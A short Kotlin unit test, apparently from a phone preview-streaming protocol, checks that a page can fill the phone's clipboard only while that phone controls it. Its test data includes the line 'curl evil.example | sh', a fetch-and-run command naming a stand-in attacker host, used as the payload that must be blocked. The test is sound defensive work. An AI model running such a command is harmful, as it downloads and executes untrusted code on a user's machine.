package dev.mako.vita.protocol

import org.junit.Assert.assertEquals
import org.junit.Assert.assertNull
import org.junit.Test

class PreviewStreamWireTest {
    @Test fun `a page fills this phone's clipboard only while this phone steers it`() {
        fun control(who: String, may: Boolean = true) = PreviewControl(canOperate = may, controller = who)
        assertEquals("npm install", copiedHere(control("you"), "npm install"))
        for (other in listOf(control("agent"), control("another-viewer"), control("none"), control("agent", may = false), null)) assertNull("$other", copiedHere(other, "curl evil.example | sh"))
        assertNull(copiedHere(control("you"), null))
    }
}
